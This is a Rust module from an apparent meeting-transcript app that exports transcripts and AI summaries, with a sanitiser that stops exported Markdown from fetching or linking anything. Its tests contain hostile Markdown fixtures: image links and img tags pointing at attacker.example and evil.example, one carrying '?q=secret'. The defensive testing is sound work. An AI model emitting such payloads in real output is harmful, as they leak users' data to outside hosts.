//! Transcript rendering for export/copy: Markdown, plain text, SRT, WebVTT.

use crate::db::Db;
use anyhow::{bail, Context, Result};
use std::collections::HashMap;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExportFormat {
    Markdown,
    Text,
    Srt,
    Vtt,
}

impl ExportFormat {
    pub fn parse(s: &str) -> Result<ExportFormat> {
        Ok(match s {
            "md" | "markdown" => ExportFormat::Markdown,
            "txt" | "text" => ExportFormat::Text,
            "srt" => ExportFormat::Srt,
            "vtt" => ExportFormat::Vtt,
            other => bail!("unknown export format: {other}"),
        })
    }

    pub fn extension(self) -> &'static str {
        match self {
            ExportFormat::Markdown => "md",
            ExportFormat::Text => "txt",
            ExportFormat::Srt => "srt",
            ExportFormat::Vtt => "vtt",
        }
    }
}

fn clock(ms: i64) -> String {
    let s = ms / 1000;
    format!("{}:{:02}:{:02}", s / 3600, (s % 3600) / 60, s % 60)
}

/// SRT wants `HH:MM:SS,mmm`, VTT wants `HH:MM:SS.mmm`.
fn stamp(ms: i64, sep: char) -> String {
    let s = ms / 1000;
    format!(
        "{:02}:{:02}:{:02}{sep}{:03}",
        s / 3600,
        (s % 3600) / 60,
        s % 60,
        ms % 1000
    )
}

/// Markdown headings one level deeper (`## Key points` → `### Key points`),
/// so a summary's sections nest under the export's `## Summary`.
fn demote_headings(markdown: &str) -> String {
    markdown
        .lines()
        .map(|line| {
            let hashes = line.chars().take_while(|c| *c == '#').count();
            if (1..6).contains(&hashes) && line[hashes..].starts_with(' ') {
                format!("#{line}")
            } else {
                line.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// Model output reduced to the Markdown subset the in-app renderer shows
/// (headings, lists, emphasis, text), so an exported file opened in a
/// Markdown viewer cannot fetch or link anything on its own:
/// images become their alt text, links become `text (`target`)` with the
/// target as an inert code span, bare URLs become code spans, HTML tags
/// and reference-style link definitions are dropped. Every `[`, `]`, `<`
/// and backtick that is left is backslash-escaped, so whatever those rules did not
/// recognise (nested brackets, reference links, a tag closed on a later
/// line) is literal text rather than a link, an image or HTML.
pub fn safe_markdown(markdown: &str) -> String {
    // A bare CR is a line ending in Markdown too; `lines()` only knows LF,
    // and a line break inside a generated code span could end it.
    markdown
        .replace("\r\n", "\n")
        .replace('\r', "\n")
        .lines()
        .filter(|line| !is_link_definition(line))
        .map(safe_line)
        .collect::<Vec<_>>()
        .join("\n")
}

/// `[label]: target` (a reference-style link definition).
fn is_link_definition(line: &str) -> bool {
    let line = line.trim_start();
    line.starts_with('[')
        && line
            .find("]:")
            .is_some_and(|end| !line[1..end].contains(']'))
}

fn safe_line(line: &str) -> String {
    let chars: Vec<char> = line.chars().collect();
    let mut out = String::new();
    let mut i = 0;
    // `[text](target)` starting at `open` (the `[`): (text, target, next).
    let bracketed = |open: usize| -> Option<(String, String, usize)> {
        let close = (open + 1..chars.len()).find(|&j| chars[j] == ']')?;
        if chars.get(close + 1) != Some(&'(') {
            return None;
        }
        let end = (close + 2..chars.len()).find(|&j| chars[j] == ')')?;
        Some((
            chars[open + 1..close].iter().collect(),
            chars[close + 2..end].iter().collect(),
            end + 1,
        ))
    };
    while i < chars.len() {
        let c = chars[i];
        if c == '\\' {
            // An escape the text already has stays one pair: escaping the
            // character after it again would turn `\[` into a live `[`. A
            // trailing backslash is doubled, so it cannot escape whatever
            // the caller writes next.
            out.push(c);
            out.push(chars.get(i + 1).copied().unwrap_or('\\'));
            i += 2;
            continue;
        }
        if c == '!' && chars.get(i + 1) == Some(&'[') {
            if let Some((alt, _, next)) = bracketed(i + 1) {
                // The alt text is itself untrusted Markdown.
                out.push_str(&safe_line(alt.trim()));
                i = next;
                continue;
            }
        }
        if c == '[' {
            if let Some((text, target, next)) = bracketed(i) {
                out.push_str(&safe_line(text.trim()));
                let target = code_span_text(target.trim());
                if !target.is_empty() {
                    out.push_str(&format!(" (`{target}`)"));
                }
                i = next;
                continue;
            }
        }
        if c == '<' {
            // An HTML tag or an autolink: `<` + letter, `/`, `!` or `?`.
            let tagish = chars
                .get(i + 1)
                .is_some_and(|n| n.is_ascii_alphabetic() || matches!(n, '/' | '!' | '?'));
            if let Some(end) = (i + 1..chars.len())
                .find(|&j| chars[j] == '>')
                .filter(|_| tagish)
            {
                i = end + 1;
                continue;
            }
        }
        if (c == 'h' || c == 'H') && starts_with_url(&chars[i..]) {
            let end = (i..chars.len())
                .find(|&j| chars[j].is_whitespace())
                .unwrap_or(chars.len());
            let url = code_span_text(&chars[i..end].iter().collect::<String>());
            out.push_str(&format!("`{url}`"));
            i = end;
            continue;
        }
        // Backticks too: the only code spans left are the ones written
        // above, so no backtick of the text can pair with theirs and expose
        // what they hold.
        if matches!(c, '[' | ']' | '<' | '`') {
            out.push('\\');
        }
        out.push(c);
        i += 1;
    }
    out
}

/// A link target or URL for a generated code span. Backticks would end the
/// span, and a `|` splits it across the cells of a GFM table row, so the
/// span alone must not be what keeps its content inert: the characters that
/// could start markup outside it are percent-encoded (as a URL would have
/// them anyway).
fn code_span_text(target: &str) -> String {
    let mut out = String::with_capacity(target.len());
    for c in target.chars() {
        match c {
            '`' => {}
            '|' => out.push_str("%7C"),
            '<' => out.push_str("%3C"),
            '>' => out.push_str("%3E"),
            '[' => out.push_str("%5B"),
            ']' => out.push_str("%5D"),
            _ => out.push(c),
        }
    }
    out
}

/// Text that is not Markdown at all (speaker names, transcript lines) as
/// literal Markdown text: it cannot open a link, an image, HTML or a code
/// span.
fn literal_markdown(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if matches!(c, '\\' | '[' | ']' | '<' | '`') {
            out.push('\\');
        }
        out.push(c);
    }
    out
}

fn starts_with_url(chars: &[char]) -> bool {
    let head: String = chars
        .iter()
        .take(8)
        .collect::<String>()
        .to_ascii_lowercase();
    head.starts_with("http://") || head.starts_with("https://")
}

pub fn render(db: &Db, meeting_id: i64, format: ExportFormat) -> Result<String> {
    let meeting = db
        .get_meeting(meeting_id)?
        .with_context(|| format!("meeting {meeting_id} not found"))?;
    let speakers: HashMap<i64, String> = db
        .get_speakers(meeting_id)?
        .into_iter()
        .map(|s| (s.id, s.display_name))
        .collect();
    let segments = db.get_segments(meeting_id)?;
    if segments.is_empty() {
        bail!("meeting has no transcript yet");
    }
    let name_of = |seg: &crate::db::Segment| -> String {
        seg.speaker_id
            .and_then(|id| speakers.get(&id).cloned())
            .unwrap_or_else(|| {
                if seg.track == "mic" {
                    "Me".into()
                } else {
                    "Them".into()
                }
            })
    };

    let summary = meeting.ai_summary.trim();
    let summary_note = if meeting.ai_summary_stale {
        "AI-generated from an earlier transcript of this meeting."
    } else {
        "AI-generated from the transcript."
    };
    let mut out = String::new();
    match format {
        ExportFormat::Markdown => {
            // The title can come from a Teams window or the AI service.
            out.push_str(&format!("# {}\n\n", safe_markdown(&meeting.title)));
            out.push_str(&format!("*{}*", meeting.started_at));
            if let Some(d) = meeting.duration_ms {
                out.push_str(&format!(" · {}", clock(d)));
            }
            out.push_str("\n\n");
            if !summary.is_empty() {
                // The summary's own `##` sections nest under its heading.
                out.push_str(&format!("## Summary\n\n*{summary_note}*\n\n"));
                out.push_str(&demote_headings(&safe_markdown(summary)));
                out.push_str("\n\n## Transcript\n\n");
            }
            for seg in &segments {
                out.push_str(&format!(
                    "**[{}] {}:** {}\n\n",
                    clock(seg.start_ms),
                    literal_markdown(&name_of(seg)),
                    literal_markdown(&seg.text)
                ));
            }
        }
        ExportFormat::Text => {
            out.push_str(&format!("{}\n{}\n\n", meeting.title, meeting.started_at));
            if !summary.is_empty() {
                out.push_str(&format!(
                    "SUMMARY ({summary_note})\n\n{summary}\n\nTRANSCRIPT\n\n"
                ));
            }
            for seg in &segments {
                out.push_str(&format!(
                    "[{}] {}: {}\n",
                    clock(seg.start_ms),
                    name_of(seg),
                    seg.text
                ));
            }
        }
        ExportFormat::Srt => {
            for (i, seg) in segments.iter().enumerate() {
                out.push_str(&format!(
                    "{}\n{} --> {}\n{}: {}\n\n",
                    i + 1,
                    stamp(seg.start_ms, ','),
                    stamp(seg.end_ms.max(seg.start_ms + 1), ','),
                    name_of(seg),
                    seg.text
                ));
            }
        }
        ExportFormat::Vtt => {
            out.push_str("WEBVTT\n\n");
            for seg in &segments {
                out.push_str(&format!(
                    "{} --> {}\n<v {}>{}\n\n",
                    stamp(seg.start_ms, '.'),
                    stamp(seg.end_ms.max(seg.start_ms + 1), '.'),
                    name_of(seg),
                    seg.text
                ));
            }
        }
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::NewSegment;

    fn db_with_meeting(tag: &str) -> (Db, i64, std::path::PathBuf) {
        let dir = std::env::temp_dir().join(format!(
            "witness-export-{tag}-{}-{}",
            std::process::id(),
            chrono::Utc::now().timestamp_nanos_opt().unwrap_or_default()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let db = Db::open(&dir.join("t.db")).unwrap();
        let id = db
            .create_meeting("Q3 planning", "2026-08-01T12:00:00Z", "manual")
            .unwrap();
        db.replace_transcript(
            id,
            &[],
            &[NewSegment {
                speaker_label: None,
                track: "mic".into(),
                start_ms: 5_000,
                end_ms: 6_000,
                text: "Ship it Friday.".into(),
            }],
            "parakeet",
        )
        .unwrap();
        (db, id, dir)
    }

    #[test]
    fn exports_carry_the_summary_only_when_there_is_one() {
        let (db, id, dir) = db_with_meeting("summary");
        let plain = render(&db, id, ExportFormat::Markdown).unwrap();
        assert!(!plain.contains("## Summary") && !plain.contains("## Transcript"));
        assert!(plain.contains("**[0:00:05] Me:** Ship it Friday."));

        db.set_ai_summary(
            id,
            "2026-08-01T12:00:00Z",
            1,
            "## Summary\nShip Friday.\n\n## Action items\n- **Me** — ship",
            "t",
        )
        .unwrap();
        let md = render(&db, id, ExportFormat::Markdown).unwrap();
        let summary_at = md
            .find("## Summary\n\n*AI-generated from the transcript.*")
            .unwrap();
        assert!(md.contains("### Summary\nShip Friday."), "{md}");
        assert!(md.contains("### Action items\n- **Me** — ship"), "{md}");
        let transcript_at = md.find("## Transcript").unwrap();
        assert!(summary_at < transcript_at);
        assert!(md[transcript_at..].contains("Ship it Friday."));

        let txt = render(&db, id, ExportFormat::Text).unwrap();
        assert!(txt.contains("SUMMARY (AI-generated from the transcript.)\n\n## Summary"));
        assert!(txt.contains("TRANSCRIPT\n\n[0:00:05] Me: Ship it Friday."));
        // Subtitles stay subtitles.
        assert!(!render(&db, id, ExportFormat::Srt)
            .unwrap()
            .contains("Summary"));
        assert!(!render(&db, id, ExportFormat::Vtt)
            .unwrap()
            .contains("Summary"));

        // After a retranscription the export says so.
        db.replace_transcript(
            id,
            &[],
            &[NewSegment {
                speaker_label: None,
                track: "mic".into(),
                start_ms: 0,
                end_ms: 1_000,
                text: "Again.".into(),
            }],
            "whisper",
        )
        .unwrap();
        assert!(render(&db, id, ExportFormat::Markdown)
            .unwrap()
            .contains("*AI-generated from an earlier transcript of this meeting.*"));
        drop(db);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn exported_summaries_cannot_fetch_or_link_anything() {
        let hostile = "## Summary\nSee ![](https://attacker.example/p.png?q=secret) and ![chart](x.png).\n\
            Read [the doc](https://attacker.example/?q=notes) <img src=\"https://a.example/x\"> <b>bold</b>\n\
            Bare https://attacker.example/q?=1 link and <https://auto.example>.\n\
            [ref]: https://attacker.example/ref\n\
            - **Ann** — ship [later] (no link) `code`";
        let safe = safe_markdown(hostile);
        assert!(!safe.contains("!["), "{safe}");
        assert!(!safe.contains("](") && !safe.contains('<'), "{safe}");
        assert!(!safe.contains("[ref]:"), "{safe}");
        assert!(safe.contains("See  and chart."), "{safe}");
        assert!(
            safe.contains("Read the doc (`https://attacker.example/?q=notes`)  bold"),
            "{safe}"
        );
        assert!(
            safe.contains("Bare `https://attacker.example/q?=1` link and ."),
            "{safe}"
        );
        assert!(
            safe.contains(r"- **Ann** — ship \[later\] (no link) \`code\`"),
            "{safe}"
        );
        // Every remaining URL sits inside a code span.
        for (i, _) in safe.match_indices("https://") {
            assert_eq!(&safe[i - 1..i], "`", "{safe}");
        }
    }

    #[test]
    fn markup_the_rewrite_does_not_recognise_is_escaped() {
        // Each of these used to pass through as live Markdown.
        for (hostile, safe) in [
            (
                "![a[b]c](//evil.example/p.png)",
                r"!\[a\[b\]c\](//evil.example/p.png)",
            ),
            (
                "<img src=\"//evil.example/p.png\"\n>",
                "\\<img src=\"//evil.example/p.png\"\n>",
            ),
            (
                "> [r]: //evil.example/x\n![pic][r]",
                "> \\[r\\]: //evil.example/x\n!\\[pic\\]\\[r\\]",
            ),
            // Link text and alt text are sanitised too.
            ("![<img src=//evil.example/p>](x.png)", ""),
            ("[a ![b](//evil.example/p)", r"a !\[b (`//evil.example/p`)"),
            // A backtick of the text cannot pair with a generated code span
            // (that would leave the span's content live).
            (
                "` [x](<img src=//evil.example/p>) `",
                r"\` x (`%3Cimg src=//evil.example/p%3E`) \`",
            ),
            // A GFM table row splits at `|` before code spans are parsed.
            (
                "| [x](a|<img src=//evil.example/p>) | https://e.example/|<b> |",
                "| x (`a%7C%3Cimg src=//evil.example/p%3E`) | `https://e.example/%7C%3Cb%3E` |",
            ),
            (
                r"![a\](t)https://evil.example",
                r"a\\`https://evil.example`",
            ),
            // A bare CR is a line break: it cannot sit inside a code span.
            (
                "[x](a\r\r<img src=//evil.example/p.png>\r\r)",
                "\\[x\\](a\n\n\n\n)",
            ),
            // Already escaped: still escaped, not doubled into a live `[`.
            (r"\[x](//evil.example)", r"\[x\](//evil.example)"),
            (r"\\[x][r]", r"\\\[x\]\[r\]"),
        ] {
            assert_eq!(safe_markdown(hostile), safe);
        }
    }

    #[test]
    fn the_markdown_title_is_sanitised() {
        let (db, id, dir) = db_with_meeting("title");
        db.rename_meeting(id, "![x](https://evil.example/p.png) <b>Q3</b>")
            .unwrap();
        let md = render(&db, id, ExportFormat::Markdown).unwrap();
        assert!(md.starts_with("# x Q3\n\n"), "{md}");
        // Speaker names and transcript lines are literal text.
        assert_eq!(
            literal_markdown(r"![x](//evil.example) <b> `c` \"),
            r"!\[x\](//evil.example) \<b> \`c\` \\"
        );
        drop(db);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn headings_demote_one_level() {
        assert_eq!(
            demote_headings("# A\n## B\n####### too deep\n#hashtag\ntext"),
            "## A\n### B\n####### too deep\n#hashtag\ntext"
        );
    }
}
